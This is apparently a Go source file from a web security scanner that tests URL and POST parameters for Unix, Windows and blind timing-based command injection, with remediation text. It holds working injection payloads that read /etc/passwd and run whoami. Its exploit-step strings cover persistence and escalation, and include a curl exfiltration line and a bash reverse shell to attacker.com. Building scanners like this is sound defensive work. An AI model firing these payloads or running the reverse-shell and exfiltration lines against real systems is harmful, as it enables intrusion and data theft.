package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"
)

// ============================================================
//  Enhanced Command Injection Checks
// ============================================================

// checkCmdSubshell tests $(...) and ${IFS} bypass patterns
func (s *Scanner) checkCmdSubshell(target string, client *http.Client) []Finding {
	payloads := []struct {
		payload string
		label   string
	}{
		{`$(id)`, "subshell $()"},
		{"`id`", "backtick subshell"},
		{`${IFS}id${IFS}`, "IFS bypass"},
		{`$(cat${IFS}/etc/passwd)`, "IFS path subshell"},
		{`$((1))id`, "arithmetic subshell"},
		{`a;id;b`, "semicolon"},
		{`a||id`, "or-operator"},
		{`a&&id`, "and-operator"},
	}
	params := paramsOr(target, "cmd", "exec", "run", "command", "shell", "query", "input", "data", "value", "test")
	for _, param := range params {
		for _, p := range payloads {
			testURL := injectParam(target, param, p.payload)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			if strings.Contains(body, "uid=") && strings.Contains(body, "gid=") {
				cves := LookupCVEs("cmdi-pipe", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "cmdi-subshell",
					Severity:   SeverityCritical,
					CVSS:       9.8,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    p.payload,
					Evidence:   fmt.Sprintf("Command output (uid/gid) reflected via %s in param %q", p.label, param),
					Description: "Command injection via " + p.label + ": user-supplied input is evaluated as a shell expression, " +
						"yielding OS command execution. Full system compromise is achievable.",
					Remediation: "Never pass user input to shell interpreters. Use execve() with argument arrays instead of shell=True. " +
						"If shell execution is unavoidable, use a strict allowlist for all inputs.",
					PoC: fmt.Sprintf("curl '%s'", testURL),
					ExploitSteps: []string{
						"1. Confirm RCE: uid=/gid= output in response body",
						"2. Execute arbitrary commands: whoami, hostname, cat /etc/passwd",
						"3. Establish persistence: write cron job or SSH key",
						"4. Escalate: check sudo -l, SUID binaries, writable cron paths",
					},
					CVEs: cves,
					References: []string{
						"https://owasp.org/www-community/attacks/Command_Injection",
						"https://portswigger.net/web-security/os-command-injection",
					},
				})}
			}
			// POST variant
			postBody := injectBodyParam(nil, param, p.payload)
			body, postResp, err := doPost(client, target, "application/x-www-form-urlencoded", postBody)
			if err == nil && strings.Contains(body, "uid=") && strings.Contains(body, "gid=") {
				cves := LookupCVEs("cmdi-pipe", s.CVEDBPath)
				return []Finding{withRaw(postResp, body, Finding{
					CheckName:   "cmdi-subshell",
					Severity:    SeverityCritical,
					CVSS:        9.8,
					Confidence:  ConfidenceHigh,
					URL:         target,
					Parameter:   param + " (POST)",
					Payload:     p.payload,
					Evidence:    fmt.Sprintf("Command output reflected via %s in POST body", p.label),
					Description: "Command injection via POST body: " + p.label + " expression evaluated by shell.",
					Remediation: "Sanitise all inputs before any shell invocation. Prefer exec arrays over sh -c.",
					PoC:         fmt.Sprintf("curl -X POST -d '%s=%s' '%s'", param, p.payload, target),
					CVEs:        cves,
					References:  []string{"https://portswigger.net/web-security/os-command-injection"},
				})}
			}
		}
	}
	return nil
}

// checkCmdWindows tests Windows-specific command injection payloads
func (s *Scanner) checkCmdWindows(target string, client *http.Client) []Finding {
	payloads := []struct {
		payload string
		label   string
		signal  string
	}{
		// Each signal is text only the command's output contains, never the
		// payload itself, so an application that echoes input is not reported.
		{`& whoami /groups`, "cmd.exe & operator", "GROUP INFORMATION"},
		{`| dir`, "cmd.exe | pipe", "Volume in drive"},
		{`; Get-Process`, "PowerShell semicolon", "NPM(K)"},
		{`$(Get-Process)`, "PowerShell subshell", "NPM(K)"},
		{`& echo pry%OS%pry`, "cmd.exe env var", "pryWindows_NTpry"},
		{`| type C:\Windows\win.ini`, "cmd.exe type", "[fonts]"},
	}
	baseline, _, _ := doGet(client, target)
	params := paramsOr(target, "cmd", "exec", "run", "command", "input", "q", "query", "search")
	for _, param := range params {
		for _, p := range payloads {
			testURL := injectParam(target, param, p.payload)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			echoFree := strings.ReplaceAll(body, p.payload, "")
			if strings.Contains(echoFree, p.signal) && !strings.Contains(baseline, p.signal) {
				cves := LookupCVEs("cmdi-pipe", s.CVEDBPath)
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "cmdi-windows",
					Severity:   SeverityCritical,
					CVSS:       9.8,
					Confidence: ConfidenceHigh,
					URL:        testURL,
					Parameter:  param,
					Payload:    p.payload,
					Evidence:   fmt.Sprintf("Windows command output signal %q in response", p.signal),
					Description: "Windows command injection via " + p.label + ": " +
						"user input is evaluated by cmd.exe or PowerShell, yielding OS command execution on the Windows host.",
					Remediation: "Never pass user input to cmd.exe or PowerShell via shell=True. " +
						"Use .NET Process.Start() with explicit argument arrays. " +
						"Sanitise inputs with a strict allowlist.",
					PoC: fmt.Sprintf("curl '%s'", testURL),
					ExploitSteps: []string{
						"1. Confirm: Windows system output (whoami, dir, win.ini) appears in response",
						"2. Enumerate: & net user, & ipconfig /all, & net localgroup administrators",
						"3. Escalate: check if running as SYSTEM or local admin",
						"4. Persist: & sc create, & schtasks /create, & reg add",
					},
					CVEs:       cves,
					References: []string{"https://portswigger.net/web-security/os-command-injection"},
				})}
			}
		}
	}
	return nil
}

// checkCmdInjectionTiming detects blind command injection via sleep-induced response delay.
// Uses baseline timing measurement and zero-delay confirmation to reduce false positives.
func (s *Scanner) checkCmdInjectionTiming(target string, client *http.Client) []Finding {
	const sleepSecs = 5
	sleepPayloads := []struct {
		payload string
		confirm string // zero-delay confirmation payload
		label   string
	}{
		{fmt.Sprintf("; sleep %d", sleepSecs), "; sleep 0", "Unix sleep semicolon"},
		{fmt.Sprintf("| sleep %d", sleepSecs), "| sleep 0", "Unix sleep pipe"},
		{fmt.Sprintf("& timeout /t %d", sleepSecs), "& timeout /t 0", "Windows timeout"},
		{fmt.Sprintf("$(sleep %d)", sleepSecs), "$(sleep 0)", "Unix sleep subshell"},
		{fmt.Sprintf("`sleep %d`", sleepSecs), "`sleep 0`", "Unix sleep backtick"},
		{fmt.Sprintf("& ping -n %d 127.0.0.1", sleepSecs), "& ping -n 1 127.0.0.1", "Windows ping loop"},
		{fmt.Sprintf(";+sleep+%d", sleepSecs), ";+sleep+0", "sleep URL-encoded"},
	}
	params := paramsOr(target, "cmd", "exec", "run", "command", "input", "q", "data", "value")

	// Measure baseline: average of 2 normal requests.
	var baseline time.Duration
	for i := 0; i < 2; i++ {
		bStart := time.Now()
		_, _, bErr := doGet(client, target)
		if bErr != nil {
			break
		}
		baseline += time.Since(bStart)
	}
	baseline /= 2

	for _, param := range params {
		for _, p := range sleepPayloads {
			testURL := injectParam(target, param, p.payload)
			start := time.Now()
			_, _, err := doGet(client, testURL)
			elapsed := time.Since(start)
			if err == nil && elapsed >= time.Duration(sleepSecs-1)*time.Second && elapsed > baseline+2500*time.Millisecond {
				// Confirm with zero-delay payload — response should return to baseline.
				confirmURL := injectParam(target, param, p.confirm)
				cStart := time.Now()
				_, _, cErr := doGet(client, confirmURL)
				cElapsed := time.Since(cStart)
				if cErr == nil && cElapsed < baseline+2500*time.Millisecond {
					cves := LookupCVEs("blind-cmdi", s.CVEDBPath)
					return []Finding{{
						CheckName:  "cmdi-blind-timing",
						Severity:   SeverityCritical,
						CVSS:       9.0,
						Confidence: ConfidenceMedium,
						URL:        testURL,
						Parameter:  param,
						Payload:    p.payload,
						Evidence:   fmt.Sprintf("baseline=%v, sleep=%v, confirm(0)=%v — timing confirms %s execution", baseline.Round(time.Millisecond), elapsed.Round(time.Millisecond), cElapsed.Round(time.Millisecond), p.label),
						Description: "Blind command injection via timing: the application passes unsanitised input to a shell command, " +
							"confirmed by baseline comparison and zero-delay confirmation. " +
							"No output is returned, but arbitrary commands execute on the server.",
						Remediation: "Eliminate shell invocations from request handlers. " +
							"Use exec arrays (os/exec.Command in Go, subprocess.run() with list in Python). " +
							"Apply strict input allowlisting if shell cannot be avoided.",
						PoC: fmt.Sprintf("# Measure response time — should be ~%ds:\ntime curl '%s'", sleepSecs, testURL),
						ExploitSteps: []string{
							fmt.Sprintf("1. Timing confirms execution: baseline=%v, sleep took %v, confirm(0) returned to %v", baseline.Round(time.Millisecond), elapsed.Round(time.Millisecond), cElapsed.Round(time.Millisecond)),
							"2. Exfiltrate via DNS: ; curl attacker.com/$(whoami|base64)",
							"3. Reverse shell: ; bash -i >& /dev/tcp/attacker.com/4444 0>&1",
							"4. Or use out-of-band channel: curl with stolen /etc/passwd content",
						},
						CVEs: cves,
						References: []string{
							"https://portswigger.net/web-security/os-command-injection",
							"https://owasp.org/www-community/attacks/Command_Injection",
						},
					}}
				}
			}
		}
	}
	return nil
}
